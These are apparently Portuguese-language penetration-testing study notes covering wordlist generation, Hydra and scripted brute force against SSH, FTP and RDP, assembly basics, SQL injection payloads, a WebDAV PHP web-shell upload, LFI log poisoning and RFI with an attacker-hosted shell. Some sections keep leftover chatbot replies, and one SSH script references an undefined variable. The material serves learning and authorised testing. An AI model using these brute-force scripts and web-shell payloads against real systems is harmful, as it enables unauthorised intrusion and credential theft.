Após isso, criar uma wordlist para seu user:

```bash
nano word

dadd
dafdaf
faefh
htdht
jykkjt

john --wordlist=word --rules --stdout > mutacao
```

Ao fazer isso, uma nova wordlist será gerada.

Outra coisa interessante seria aplicar regras:

```bash
nano /etc/john/john.conf
```

## Ataques em Senhas - Gerando uma Wordlist Personalizada

É muito importante saber gerar e personalizar wordlists de acordo com sua necessidade.

**Padrão identificado (Information Gathering):**
`nome#@357`

**Gerar lista de palavras com base no site:**

```bash
cewl www.businesscorp.com.br -m 7 -w palavras
```

Buscando no site palavras com 6 caracteres:

```bash
cewl url -m 6
```

**Exemplo:**
Gbusiness#@357

Ou usar o **Crunch**

### Gerador de Wordlists

| Caracteres | Função                |
|------------|-----------------------|
|     %      | Dígitos               |
|     ^      | Caracteres Especiais  |
|     @      | Caracteres Minúsculos |
|     ,      | Caracteres Maiúsculos |

```bash
crunch 10 10 -t senha^%% -o wordlist
#   min | max de caracteres
```

## Ataques em Senhas - Key Space Brute Force

O tipo de brute force que vai esgotar todas as possibilidades até encontrar a senha. Muito útil quando o padrão utilizado é identificado.

**Exemplo didático:**
- PIN 4 dígitos
- Senha 6 dígitos numéricos

**Exemplo real:**
Caso: Token (A2F3C5)

### Gerador de Wordlists

| Caracteres | Função                |
|------------|-----------------------|
|     %      | Dígitos               |
|     ^      | Caracteres Especiais  |
|     @      | Caracteres Minúsculos |
|     ,      | Caracteres Maiúsculos |

```bash
crunch 4 4 0123456789 -o pin

crunch 6 6 0123456789 -f charset.lst -o pin
```

O que seria esse charset? Ele contém certos padrões de senhas para ser gerado: senhas numéricas, senhas alfanuméricas e assim por diante.

## Ataques em Senhas - Hydra

### Como usar

```bash
hydra -v -l user -p admin -M file
hydra -v -L user.txt -P senhas.txt smb(tipo de protocolo)

# -l minúsculo seria apenas um user, já o -L maiúsculo seria uma lista. O mesmo vale para -p e -P, -m e -M.
```

## Reverse Brute Force

Realiza o ataque de força bruta no login e não na senha.

**Exemplo:**
Tentar usar uma senha específica em diversos logins (100928)

**Exemplo didático:**

```bash
hydra -v -L user.txt -p admin ip smb(tipo de protocolo)
```

## Brute Force - Low-Hanging Fruit

A tradução é uma merda, mas o significado é totalmente viável. Seria você testar os elos mais fracos, hosts mais fracos, pontos mais fracos e assim por diante.

Buscar os pontos mais fracos e fáceis (Ex: credenciais default)

**Exemplo didático:**

```bash
hydra -v -l root -p root -M targets ssh
```

Pode usar o hydra direto nos hosts, mas isso vai levar muito tempo, então usar o nmap para descobrir os hosts ativos e com a determinada porta aberta.

```bash
nmap --open -sS -p 22 -Pn 0.0.0.0/24 -oG ssh.txt
```

Agora o tratamento especial. O arquivo vai estar bagunçado. Então tratar com cut e outros:

```bash
cat ssh.txt | grep "Up" | cut -d " " -f 2 > targets
# cat lê o arquivo | grep pega tudo que tenha Up | cut vai separar por espaços, pegar o segundo campo e enviar para o arquivo targets
```

Usar o Hydra agora:

```bash
hydra -v -l root -p root -M targets ssh
```

### Dicas Extras sobre o Hydra

- **-s PORT**: se for definido como protocolo ssh, ele vai utilizar automaticamente a porta 22, mas se o host tiver usando outra porta, aí usa -s e porta
- **-t TASKS**: utilizar um certo número de tarefas para testes
- **-W TIME**: essa vai deixar o scan mais lento, definir um time para isso

## Brute Force - Criando um Script em Python para FTP

Antes de fazer um script de brute force, deve-se estudar as respostas do programa, padrões, etc.

Por exemplo:

### Script

```python
#!/usr/bin/python
import socket, sys, re
if len(sys.argv) != 3:
    print("Modo de uso: python3 low.py ip pass")
    sys.exit()

target = sys.argv[1]
user = sys.argv[2]

f = open("wordlist")
for palavra in f.readlines():
    print(f"Realizando Brute Force FTP: {user}:{palavra}")
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.connect((target, 21))
    s.recv(1024)

    s.send("USER " + user + "\r\n")
    s.recv(1024)
    s.send("PASS " + palavra + "\r\n")
    resposta = s.recv(1024)
    print(resposta)
    s.send("QUIT\r\n")

    if re.search('230', resposta):
        print(f"[+] senha encontrada => {palavra}")
        break

print("Não foi possível prosseguir")
```

## Brute Force - SSH Part 1: Criando um Script em Python

O módulo usado será o **Paramiko**, que é uma implementação do protocolo SSH que fornece tanto cliente como servidor.

**Primeira coisa: acessar a documentação**
https://www.paramiko.org/

### Criando o Script

```python
#!/usr/bin/python

import paramiko

client = paramiko.SSHClient()
client.load_system_host_keys()
client.set_missing_host_key_policy(paramiko.AutoAddPolicy())

ssh.connect("ip", username='root', password='root')

stdin, stdout, stderr = client.exec_command('id')

for linha in stdout.readlines():
    print(linha.strip())

ssh.close()
```

## Brute Force - SSH Part 2: Criando um Script em Python

### Melhorando o Script SSH

```python
#!/usr/bin/python

import paramiko

client = paramiko.SSHClient()
client.load_system_host_keys()
client.set_missing_host_key_policy(paramiko.AutoAddPolicy())

f = open('wordlist.txt')
for palavra in f.readlines():
    senha = palavra.strip()

    try:
        ssh.connect("ip", username='root', password=senha)
    
    except paramiko.ssh_exception.AuthenticationException:
        print(f"Testando com: {senha}")
    
    else:
        print(f"[+] Senha Encontrada: {senha}")
        break

ssh.close()
```

## Brute Force - Script "Quebra Galho" em BASH

Uma pequena gambiarra para brute force em um estado que você não tenha muitos recursos.

```bash
#!/bin/bash

for pass in $(cat senhas.txt);
do
echo "Testando senha: $pass"
xfreerdp /u:user /p:$pass /d:dominio /v:ip;
done
```

## DEV Exploitation Assembly para Pentesters - Windows

Módulo muito importante para conseguir avançar e não ficar estagnado em um local. Todo conhecimento presente nesse curso é de extrema importância para evolução.

## Introdução Assembly no Linux

### SYSCALL

- **man syscall** - Explica sobre chamadas de sistemas no Linux
- **unistd_32.h / unistd_64.h** - Contém os nomes das syscall com seus números

### Arquiteturas, Instruções e System Calls no Linux

#### 1. Arquiteturas e Instruções de Chamada de Sistema

| Arch/ABI     | Instrução        | Registrador de Número da System Call |
|--------------|------------------|--------------------------------------|
| alpha        | callsys          | v0                                   |
| arc          | trap0            | r8                                   |
| arm/OABI     | swi NR           | r7                                   |
| arm/EABI     | swi 0x0          | r7                                   |
| arm64        | svc #0           | x8                                   |
| blackfin     | excpt 0x0        | P0                                   |
| i386         | int $0x80        | eax                                  |
| ia64         | break 0x100000   | r15                                  |
| m68k         | trap #0          | d0                                   |
| microblaze   | brki r14,8       | r12                                  |
| mips         | syscall          | v0                                   |
| nios2        | trap             | r2                                   |
| parisc       | ble 0x100(%sr2, %r0) | r20                             |
| powerpc      | sc               | r0                                   |
| powerpc64    | sc               | r0                                   |
| riscv        | ecall            | a7                                   |
| s390         | svc 0            | r1                                   |
| s390x        | svc 0            | r1                                   |
| superh       | trap #0x17       | r3                                   |
| sparc/32     | t 0x10           | g1                                   |
| sparc/64     | t 0x6d           | g1                                   |
| tile         | swint1           | R10                                  |
| **x86-64**   | syscall          | rax                                  |
| **x32**      | syscall          | rax                                  |
| xtensa       | syscall          | a2                                   |

#### 2. Registradores de Argumentos por Arquitetura

| Arch/ABI   | arg0 | arg1 | arg2 | arg3 | arg4 | arg5 | arg6 | arg7 |
|------------|------|------|------|------|------|------|------|------|
| alpha      | a0   | a1   | a2   | a3   | a4   | a5   | a6   | a7   |
| arm/EABI   | r0   | r1   | r2   | r3   | r4   | r5   | r6   | r7   |
| arm64      | x0   | x1   | x2   | x3   | x4   | x5   | x6   | x7   |
| i386       | ebx  | ecx  | edx  | esi  | edi  | ebp  | -    | -    |
| x86-64     | rdi  | rsi  | rdx  | r10  | r8   | r9   | -    | -    |
| x32        | rdi  | rsi  | rdx  | r10  | r8   | r9   | -    | -    |
| ...        | ...  | ...  | ...  | ...  | ...  | ...  | ...  | ...  |

#### 3. Headers do Linux: `unistd_64.h` e `unistd_32.h`

##### Arquivo: `/usr/include/x86_64-linux-gnu/asm/unistd_64.h`

```c
#ifndef _ASM_X86_UNISTD_64_H
#define _ASM_X86_UNISTD_64_H 1

#define __NR_read 0
#define __NR_write 1
#define __NR_open 2
#define __NR_close 3
#define __NR_stat 4
#define __NR_fstat 5
```

##### Arquivo: `/usr/include/x86_64-linux-gnu/asm/unistd_32.h`

```c
#ifndef _ASM_X86_UNISTD_32_H
#define _ASM_X86_UNISTD_32_H 1

#define __NR_restart_syscall 0
#define __NR_exit 1
#define __NR_fork 2
#define __NR_read 3
#define __NR_write 4
#define __NR_open 5
```

### Assembler + Linker

#### Compilação com NASM + LD para ELF32 e ELF64

##### NASM + LD (ELF32)

```bash
nasm -f elf32 file.asm
ld -entry _main -m elf_i386 file.o -o file
```

##### NASM + LD (ELF64)

```bash
nasm -f elf64 file.asm
ld -entry _main file.o -o file
```

### Debuggers para Linux

#### 1. GDB (GNU Debugger)

- Ferramenta de linha de comando robusta e amplamente utilizada
- Permite:
  - Execução passo a passo
  - Inspeção de registradores
  - Desmontagem de código
  - Manipulação de memória
  - Breakpoints e watchpoints

```bash
gdb ./arquivo
```

## Sintaxes Assembly

### Sintaxe Intel vs AT&T

```asm
; ----------------------------
; Sintaxe Intel
; Ordem: destino ← origem
; ----------------------------
MOV eax, 3

xor eax, eax
mov eax, 0x2328
push eax
mov ebx, 0x76129010
call ebx

; ----------------------------
; Sintaxe AT&T
; Ordem: origem → destino
; % para registradores, $ para números
; Tamanho:
;   Q = 8 bytes
;   L = 4 bytes
;   W = 2 bytes
;   B = 1 byte
; ----------------------------
MOVL $0x3, %eax

xor %eax, %eax
mov $0x2328, %eax
push %eax
mov $0x76129010, %ebx
call *%ebx
```

## Organização Básica de Computadores

```
                      Placa Mãe
CPU ------------------>Barramento<-------------------Memória
                           |
                           |
                           |
                           |
                           |
                           |
                           |
             Dispositivos de Entrada e Saída
```

### CPU - Central Processing Unit

A CPU é o "cérebro" de um computador e é responsável por realizar diversas operações lógicas, aritméticas, processamento de dados, etc.

O processador é responsável por executar o código de máquina de um programa de computador.

**Machine Code** é um conjunto de instruções que a CPU processa. Essas instruções movem dados, realizam operações lógicas, aritméticas, etc.

Essas instruções são representadas em formato hexadecimal:

```
31 c0
b8 28 23 00 00
50
bb 10 90 12 76
ff d3
```

## Assembly

O código de máquina pode ser traduzido em um código mnemônico conhecido como assembly (ASM).

```
31 c0
b8 28 23 00 00
50
bb 10 90 12 76
ff d3
```

```asm
xor eax, eax
mov eax, 0x2328
push eax
mov ebx, 0x76129010
call ebx
```

## Pentest WEB — Web Hacking

### Linguagem SQL

O **SQL** é essencial para gerenciar, consultar e armazenar dados em uma aplicação — tarefas frequentes durante um pentest. Abaixo estão comandos e exemplos úteis no contexto de pentest web.

> Importante: sempre finalize comandos com `;` quando estiver no cliente MySQL.

#### Iniciando o serviço MySQL

```bash
service mysql start
```

#### Comandos básicos

Mostrar bancos de dados:

```sql
SHOW DATABASES;
```

Mostrar qual base está selecionada:

```sql
SELECT DATABASE();
```

Mostrar usuário atual:

```sql
SELECT USER();
```

Mostrar versão do servidor:

```sql
SELECT VERSION();
```

Criar um banco de dados (maiúsculas/minúsculas são só estilo):

```sql
CREATE DATABASE nome;
```

Usar um banco de dados:

```sql
USE nome_do_banco;
```

Mostrar tabelas do banco atual:

```sql
SHOW TABLES;
```

Criar tabela (exemplo):

```sql
CREATE TABLE usuarios (
  id INT PRIMARY KEY AUTO_INCREMENT,
  login VARCHAR(50) NOT NULL,
  senha VARCHAR(255) NOT NULL
);
```

Mostrar estrutura (colunas) de uma tabela:

```sql
DESCRIBE usuarios;
```

Selecionar dados:

```sql
SELECT id FROM usuarios;
```

Inserir dados (exemplo):

```sql
INSERT INTO usuarios (id, login, senha) VALUES (1, 'admin', 'admin');
INSERT INTO usuarios (id, login, senha) VALUES (2, 'admin', '123');
INSERT INTO usuarios (id, login, senha) VALUES (3, 'admin', 'admin123');
```

Selecionar todos os campos:

```sql
SELECT * FROM usuarios;
```

Selecionar uma coluna:

```sql
SELECT login FROM usuarios;
SELECT senha FROM usuarios;
```

Seleções com condições:

```sql
SELECT * FROM usuarios WHERE id = 1;
SELECT * FROM usuarios ORDER BY login;
```

Deletar dados:

```sql
DELETE FROM usuarios WHERE id = 7;
```

---

### MySQL — funções e comandos úteis

Criar usuário com senha:

```sql
CREATE USER 'nome'@'localhost' IDENTIFIED BY 'senha';
```

Concatenar colunas:

```sql
SELECT CONCAT(login, ':', senha) FROM usuarios;
```

Versão via variável:

```sql
SELECT @@version;
```

Operação aritmética:

```sql
SELECT 123 + 233;
```

Ler arquivo do servidor (necessita permissões e é perigoso — só usar em ambiente autorizado):

```sql
SELECT LOAD_FILE('/var/www/html/index.html');
```

Forçar delay (útil em time-based blind SQLi):

```sql
SELECT SLEEP(2);
```

Converter código para caractere:

```sql
SELECT CHAR(65); -- retorna 'A'
```

Tamanho de string (corrigido):

```sql
SELECT LENGTH('nome');
```

Substring:

```sql
SELECT SUBSTRING('nome', 1, 2); -- 'de'
```

Remover base:

```sql
DROP DATABASE teste;
```

---

### Entendendo o SQL Injection (Bypass)

O SQL Injection (SQLi) ocorre quando entradas do usuário são concatenadas diretamente em consultas SQL sem validação ou parametrização.

Exemplo de consulta vulnerável:

```sql
SELECT * FROM usuarios WHERE login = 'user' AND senha = '123';
```

Bypass clássico (inserindo payload na entrada `login`):

```sql
-- Se a aplicação montar: SELECT * FROM usuarios WHERE login = '<INPUT>' AND senha = '<PASS>';
-- Payload no login:  ' OR 1=1; --
SELECT * FROM usuarios WHERE login = '' OR 1=1; --' AND senha = 'qualquer';
```

Notas:

* `--` ou `#` comentam o restante da query (dependendo do SGDB).
* `OR 1=1` torna a condição sempre verdadeira, retornando linhas sem precisar da senha.
* Em alguns sistemas há verificação de número de linhas (expected single row). Nesses casos, técnicas de blind SQLi ou `LIMIT 1` podem ser usadas:

```sql
SELECT * FROM usuarios WHERE login = 'user' OR 1=1 LIMIT 1; --' AND senha = 'x';
```

Exemplos de payloads (para fins de pentest autorizado):

* `' OR '1'='1' -- `
* `admin' -- `
* `' OR SLEEP(5) -- ` (time-based blind)

Excelente observação\! Você está descrevendo o ataque de **SQL Injection (SQLi) do tipo Error-Based** (Baseado em Erros), que de fato se apoia na má prática do servidor de retornar mensagens de erro detalhadas ao usuário.

Vou expandir a explicação, detalhando o mecanismo e as implicações de segurança:

-----

### SQL Injection (SQLi) - Error-Based

O **SQL Injection Baseado em Erros** (*Error-Based SQL Injection*) é um tipo de ataque SQLi que explora a configuração incorreta de uma aplicação web, que permite que as **mensagens de erro do banco de dados sejam exibidas diretamente ao usuário** na página.

Essa técnica é muito eficiente porque a mensagem de erro se torna um **canal de comunicação** entre o atacante e o banco de dados.

#### O Mecanismo

O ataque segue o seguinte fluxo:

1.  **Identificação:** O atacante envia uma entrada simples (como uma aspa simples `'`) em um campo vulnerável (ex: login, URL, parâmetro de busca).
2.  **Confirmação da Vulnerabilidade:** Se a aplicação estiver vulnerável e não estiver configurada para ocultar erros, o servidor irá falhar e retornar uma mensagem de erro SQL detalhada (ex: `Syntax error near '...'`). **Este erro confirma a vulnerabilidade.**
3.  **Extração de Dados:** O atacante então manipula a *query* SQL, inserindo comandos ou funções que forçam o banco de dados a **incluir dados sensíveis** (como nomes de tabelas, nomes de colunas, ou até mesmo senhas) dentro da própria mensagem de erro.

#### Exemplo de Exploração

Vamos supor que o código vulnerável no servidor seja:

```sql
"SELECT * FROM produtos WHERE id = " + user_input
```

O atacante pode usar funções específicas do SQL que concatenam (juntam) o resultado de uma *query* com uma string, forçando o resultado a aparecer no erro.

##### Payload para Forçar Erro com Dados

O atacante injeta um payload que usa a função `EXTRACTVALUE` ou `UPDATEXML` (comum no MySQL) para extrair o nome da base de dados e colocá-lo no erro.

**Injeção na URL (ou formulário):**

```
' AND (EXTRACTVALUE(0x0a, CONCAT(0x0a, (SELECT database()))))--
```

1.  O atacante fecha a aspa simples original ( `'` ).
2.  O comando `EXTRACTVALUE` é executado, tentando extrair dados de um formato XML inválido (o que é um erro), mas forçando o erro a incluir o resultado de uma *query* interna (`SELECT database()`).
3.  O `--` (ou `#`) comenta o restante da *query* SQL original.

**Resultado:**

Em vez de exibir "Item não encontrado", a aplicação exibe um erro de sintaxe SQL, e no meio do erro, aparece o nome da base de dados:

> **ERRO:** `XPATH syntax error: 'O nome da base de dados é_aqui'`

O atacante repete esse processo, trocando a *query* interna (`SELECT database()`) por outras para extrair nomes de tabelas, nomes de colunas, e, finalmente, dados de usuários e senhas.

---

#### Ferramentas recomendadas

* **Gobuster** (fuzzing de diretórios/arquivos)
* **curl** (testes manuais de métodos HTTP)
* **nc / ncat** (conexões TCP simples)
* **cadaver / davtest** (testes WebDAV)
* **Burp Suite / ZAP** (proxy e fuzzing interativo)

---

### 1.1. Enumeração de diretórios e arquivos (Gobuster)

Exemplos corrigidos e explicação das flags:

Busca por diretórios (listagem simples):

```bash
gobuster dir -u https://exemplo.com -w /usr/share/wordlists/dirb/big.txt -e -s "200,302,401"
```

* `-u` URL alvo
* `-w` wordlist
* `-e` mostra entradas com extensões também
* `-s` códigos de status a exibir (ex.: 200 OK, 302 Redirect, 401 Unauthorized)

Busca por arquivos com extensões:

```bash
gobuster dir -u https://exemplo.com -w /usr/share/wordlists/dirb/big.txt -x php,txt,sql,bkp -e
```

* `-x` lista de extensões separadas por vírgula
* `-e` para ver diretórios e os itens com extensão

Dicas:

* Use wordlists específicas por tecnologia (e.g., wordlists para Wordpress, Joomla).
* Ajuste `--threads` conforme capacidade do alvo para evitar DoS.
* Combine com `-k` / `--no-tls-validation` se necessário em lab.

---

### 1.2. Testar quais métodos HTTP o servidor aceita

```bash
curl -i -X OPTIONS https://exemplo.com -v
```

* Procure pelo header `Allow:` com os métodos permitidos (GET, POST, PUT, DELETE, OPTIONS, PROPFIND, etc).
* Em servidores WebDAV, métodos como `PROPFIND`, `PROPPATCH`, `MKCOL`, `DELETE`, `PUT` podem estar presentes.

---

#### 1.3. Conexão TCP direta (netcat)

```bash
nc -v exemplo.com 80
```

* Útil para falar diretamente com o serviço HTTP (enviar requisições raw) ou verificar portas abertas.
* `-v` verbose. Em `ncat` use `--ssl` se for HTTPS (ou use openssl s_client).

---

### 2. WebDAV — conceitos rápidos

WebDAV (Web Distributed Authoring and Versioning) é uma extensão do HTTP que permite gerenciamento remoto de arquivos (upload, download, criação de diretórios, remoção). Se mal configurado, permite upload de arquivos executáveis (por ex. shells PHP).

**Como detectar WebDAV:**

* `OPTIONS` / `PROPFIND` retornando métodos WebDAV.
* Presença de endpoints como `/webdav/`, `/dav/`, ou cabeçalhos `DAV:`.

---

#### 2.1. Upload simples com curl (PUT)

Enviar um arquivo (conteúdo via stdin):

```bash
curl -v -X PUT -d '<?php phpinfo(); ?>' https://exemplo.com/webdav/teste.php
```

Fazer upload a partir de um arquivo local:

```bash
curl -v -T ./arquivo_local.php https://exemplo.com/webdav/arquivo_remoto.php
```

* `-T` realiza upload do arquivo (equivalente `--upload-file`).
* `-d` envia dados no corpo (também funciona com PUT em muitos servidores).

Verificar conteúdo / execução:

* Acesse `https://exemplo.com/webdav/arquivo_remoto.php` no navegador ou via `curl` para confirmar upload e comportamento.

---

#### 2.2. Exemplos de payloads — *somente em teste autorizado*

Ao testar execução remota, prefira payloads que apenas exibam ambiente (por ex. `phpinfo()` ou `id`) para confirmar execução sem comprometer o alvo. Exemplo seguro para validar execução:

```bash
curl -v -X PUT -d '<?php echo get_current_user(); ?>' https://exemplo.com/webdav/valida.php
```

**Nunca** execute comandos destrutivos. Use sempre payloads não destrutivos e documente cada passo.

---

#### 2.3. Escape de caracteres em shells (quando usar curl em shell)

No Bash, caracteres `$` e `"` precisam ser escapados. Exemplos:

```bash
# Usando aspas simples evita expansão, mas dentro do PHP pode exigir escapes
curl -v -X PUT -d '<?php echo "hello"; ?>' https://exemplo.com/webdav/teste.php

# Se precisar de $ dentro do payload
curl -v -X PUT -d '<?php system($_GET["cmd"]); ?>' https://exemplo.com/webdav/shell.php
# Com escape em shell:
curl -v -X PUT -d '<?php system(\$_GET["cmd"]); ?>' https://exemplo.com/webdav/shell.php
```

---

#### 2.4. Ferramentas específicas para WebDAV

* **cadaver** — cliente WebDAV interativo:

```bash
cadaver https://exemplo.com/webdav/
# depois usar: put arquivo, get arquivo, ls, delete, mkdir
```

* **davtest** — testador automatizado de WebDAV (verifica métodos habilitados, upload, etc):

```bash
davtest --url https://exemplo.com/webdav/
```

---

### 3. Burlando/Manipulando autenticação via métodos HTTP

Algumas aplicações têm lógica de autenticação baseada no método HTTP (ex.: aplicam autenticação apenas para GET mas não para POST/PUT). Testes a realizar (novamente: somente com autorização):

Exemplo: tentar acessar um recurso protegido via POST em vez de GET:

```bash
curl -v -X POST https://exemplo.com/area-protegida/ -L
```

* Observe diferenças na resposta (status code, conteúdo).
* Teste outros métodos: `PUT`, `DELETE`, `PROPFIND`, `PROXY`, `TRACE` — alguns servidores respondem de forma diferente conforme o método.

Dica: use um proxy (Burp) para manipular cabeçalhos e ver a lógica da app em diferentes métodos sem perder contexto (cookies, CSRF tokens).

---

### 4. Verificação e resolução de erros comuns

* **500 Internal Server Error** após upload: confira permissões do arquivo, `php` parsing errors (use `curl -I` e logs do servidor).
* **403 Forbidden**: servidor pode bloquear por extensão ou configuração do `web.config`/`.htaccess`.
* **PUT sem efeito**: alguns servidores requerem `Content-Type` específico ou bloqueiam PUT por firewall.
* Para depurar, consulte logs do servidor (se tiver acesso) e use payloads simples (ex.: `<?php echo "ok"; ?>`) para confirmar upload.

---

### 5. Exemplo final — fluxo rápido (lab)

1. `OPTIONS` para identificar métodos:

   ```bash
   curl -i -X OPTIONS https://exemplo.com/webdav/ -v
   ```
2. `gobuster` para mapear diretórios:

   ```bash
   gobuster dir -u https://exemplo.com -w /usr/share/wordlists/dirb/big.txt -x php,txt,sql -e -s "200,302,401"
   ```
3. Teste de upload (arquivo não destrutivo):

   ```bash
   curl -v -T ./valida.php https://exemplo.com/webdav/valida.php
   ```
4. Verificar execução:

   ```bash
   curl -v https://exemplo.com/webdav/valida.php
   ```
5. Registrar evidências e encerrar.

---

### Sempre analisar o codigo fonte

### Buscar por vetores de Ataque

- Campos de Busca
- Campos de Login / Authenticação
- Campos de Registro / Cadrasto
- Redirecionamentos
- Parâmentros GET e POST
- Downlaod
- Upload
- Posts

### Prevenção e mitigações contra SQLi (para desenvolvedores)

1. **Use Prepared Statements / Queries parametrizadas** (sem concatenar entradas).
2. **Valide e sanitize entrada do usuário** (whitelisting sempre que possível).
3. **Princípio do menor privilégio**: a aplicação deve ter somente permissões necessárias.
4. **Escape adequado** (quando parametrização não for possível).
5. **WAF** e IDS/IPS como defesa em profundidade.
6. **Logging** e monitoramento de consultas suspeitas.
7. **Segurança em camadas**: hashing de senhas (bcrypt/Argon2), encriptação quando necessário.

---

### Exemplos de Prepared Statements

#### PHP (PDO)

```php
// Conexão
$pdo = new PDO('mysql:host=localhost;dbname=test', 'user', 'pass', [
  PDO::ATTR_ERRMODE => PDO::ERRMODE_EXCEPTION
]);

// Prepared statement (login)
$stmt = $pdo->prepare('SELECT * FROM usuarios WHERE login = ? AND senha = ?');
$stmt->execute([$login, $senha]); // parametros separados
$user = $stmt->fetch();
```

#### PHP (mysqli - prepared)

```php
$stmt = $mysqli->prepare('SELECT * FROM usuarios WHERE login = ? AND senha = ?');
$stmt->bind_param('ss', $login, $senha);
$stmt->execute();
$result = $stmt->get_result();
```

#### Python (mysql-connector)

```python
import mysql.connector

conn = mysql.connector.connect(user='user', password='pass', host='127.0.0.1', database='test')
cursor = conn.cursor(dictionary=True)
query = "SELECT * FROM usuarios WHERE login = %s AND senha = %s"
cursor.execute(query, (login, senha))
user = cursor.fetchone()
```

> Nunca construa queries concatenando strings com entrada do usuário, ex.: `"... WHERE login = '$login' ..."` — isso é inseguro.

---

### Ferramentas úteis

* sqlmap (automatizar detecção/exploração de SQLi, usar com autorização)
* Burp Suite (interceptação e fuzzing)
* mysql client / adminer / phpMyAdmin (com cuidado)
* Wappalyzer / WhatWeb (identificar tecnologias)

---

### Referências rápidas

* Sempre finalize comandos com `;` no cliente MySQL.
* Padronize nomes de tabelas/arquivos em minúsculas com `_` ou `-` para evitar problemas de case-sensitivity.
* Teste payloads de injeção apenas em ambientes com permissão.

---

### Full Path Disclosure - FPD

Full Path Disclosure é quando uma aplicação web vaza o caminho completo do sistema de arquivos do servidor (ex.: /var/www/html/app/index.php) em mensagens de erro, páginas, comentários HTML ou headers. Essa informação ajuda um atacante a mapear a estrutura do servidor e facilita ataques posteriores (file inclusion, LFI, RCE, etc.).

### Path Traversal / Directory Traversal

Path Traversal (ou Directory Traversal) é uma vulnerabilidade em que a aplicação aceita um caminho de ficheiro controlado pelo usuário sem normalizá-lo, permitindo que o atacante acesse arquivos fora do diretório permitido usando sequências tipo ../ (ou suas codificações %2e%2e%2f, etc).

### LFI (Local File Inclusion)

A vulnerabilidade **Local File Inclusion (LFI)**, ou Inclusão de Arquivo Local, é uma falha de segurança em aplicações web que permite a um atacante forçar o servidor a incluir e processar arquivos que já estão armazenados localmente no sistema.

#### Definição

O LFI ocorre quando uma aplicação web:

1.  **Aceita uma entrada do usuário** (geralmente via parâmetro de URL, cookie ou campo de formulário) para determinar o nome ou o caminho de um arquivo.
2.  **Não valida ou sanitiza** corretamente essa entrada.
3.  **Inclui dinamicamente** o arquivo especificado no código da aplicação.

#### Consequências Comuns

  * **Divulgação de Informações:** O atacante pode ler arquivos confidenciais do sistema (ex: `/etc/passwd`, arquivos de configuração).
  * **Path Traversal:** Frequentemente, o atacante usa sequências como `../` (ponto-ponto-barra) para navegar para fora do diretório raiz da web.
  * **Execução Remota de Código (RCE):** A consequência mais grave, alcançada combinando LFI com outras técnicas.

-----

### LOG Poisoning (Infecção de Logs)

O **Log Poisoning** (Envenenamento de Log), é uma técnica para transformar uma vulnerabilidade LFI (leitura de arquivo) em uma **Remote Code Execution (RCE)** (execução de comandos).

#### O Ataque em Três Etapas

A exploração se baseia em fazer o próprio servidor gravar um *payload* malicioso em um arquivo de log e, em seguida, usar o LFI para executar esse log como código.

| Passo | Objetivo | Descrição |
| :--- | :--- | :--- |
| **1. Infecção do Log** | Inserir um código malicioso no `access.log` do servidor. | O atacante injeta o *payload* (código PHP) em um *header* HTTP que o servidor registra (ex: `User-Agent`). |
| **2. Payload (O Shell)** | **`<?php system($_GET['cmd']); ?>`** | Código PHP que executa comandos do sistema (via `system()`) a partir do parâmetro de URL `cmd`. |
| **3. Exploração via LFI** | Forçar o servidor a processar o log "envenenado" como código PHP. | O atacante inclui o log via LFI; o código PHP injetado é executado, garantindo RCE. |

#### Exemplo de Exploração

##### Passo 1: Injeção do Payload (Usando Netcat)

O atacante envia o *payload* PHP dentro de um cabeçalho HTTP, como o `User-Agent`.

```bash
# 1. Conecta ao servidor web
nc -v [IP_ALVO] [PORTA]

# 2. Envia a requisição HTTP com o payload no User-Agent
# O servidor registra toda esta string no arquivo de log.
GET / HTTP/1.1
Host: [IP_ALVO]
User-Agent: <?php system($_GET['centaury']); ?>

# 3. Envia duas linhas vazias para finalizar a requisição
```

O arquivo `access.log` do servidor agora contém a *string* PHP maliciosa.

##### Passo 2: Execução do Comando (Usando a URL)

O atacante usa a vulnerabilidade LFI para incluir o log e executa o comando.

```url
http://vulneravel.com/index.php?page=../../../../var/log/apache2/access.log&centaury=id
```

**Análise da URL:**

  * `page=../../../../var/log/apache2/access.log`: Inclui o log contaminado via Path Traversal.
  * `&centaury=id`: O comando do sistema (`id`) é passado para o *payload* `system($_GET['centaury'])` que está dentro do log, resultando na **Execução Remota de Código**.
Com certeza! Aqui está a versão formatada em Markdown, explicando o **Remote File Inclusion (RFI)** e a **HTML Injection**, mantendo a clareza e o nível de detalhe.

***

### RFI (Remote File Inclusion)

#### 1. Remote File Inclusion (RFI)

O **Remote File Inclusion (RFI)**, ou Inclusão de Arquivo Remoto, é uma falha de segurança que funciona de forma similar ao LFI, mas com uma diferença crítica: em vez de incluir arquivos já existentes no servidor local, o atacante força a aplicação a **incluir e executar um arquivo de um servidor remoto** (controlado pelo atacante).

#### Mecanismo

O RFI ocorre quando a aplicação utiliza a entrada do usuário para construir um caminho de arquivo, mas permite o uso de uma **URL completa** (HTTP, FTP, etc.) no parâmetro, e o servidor tem a configuração habilitada para buscar arquivos em endereços externos.

**Exemplo de Exploração:**

* **URL Vulnerável (LFI):** `?page=conteudo.php`
* **URL de Ataque (RFI):** `?page=http://servidor-do-ataque.com/shell.txt`

O servidor da vítima tenta então processar e executar o conteúdo do arquivo `shell.txt` (que pode ser um *webshell* em PHP) hospedado no servidor do atacante.

#### Consequências

O RFI é geralmente considerado **mais grave que o LFI**, pois permite o **Remote Code Execution (RCE)** em uma única etapa, sem a necessidade de técnicas secundárias (como o Log Poisoning).

* **Execução Remota de Código (RCE):** É a principal consequência, permitindo ao atacante tomar controle total sobre o servidor da aplicação.
* **Implantação de Malware:** O atacante pode carregar e executar códigos maliciosos como *backdoors* ou *ransomware*.

***

### 2. HTML Injection (Injeção de HTML)

A **HTML Injection** é um tipo de vulnerabilidade de injeção que ocorre quando um atacante consegue inserir código HTML arbitrário em uma página web legítima.

### Mecanismo

Ocorre quando uma aplicação recebe uma entrada do usuário (como um comentário, nome de usuário, ou parâmetro de URL) e a exibe na página **sem tratamento ou codificação adequada** (sem converter caracteres como `<` e `>` para suas entidades HTML).

* **O que o atacante faz?** Em vez de digitar um texto normal, ele insere tags HTML (ex: `<h1>Minha Injeção</h1>` ou `<img src='url_falsa'>`).
* **O que o navegador faz?** O navegador da vítima, ao receber a resposta do servidor, interpreta o código injetado como parte legítima da página e o renderiza.

### Consequências

O principal objetivo do HTML Injection é alterar a aparência e a estrutura da página para manipular a percepção do usuário.

* **Defacement (Desfiguração):** Alterar o visual da página (ex: injetar uma mensagem grande ou uma imagem).
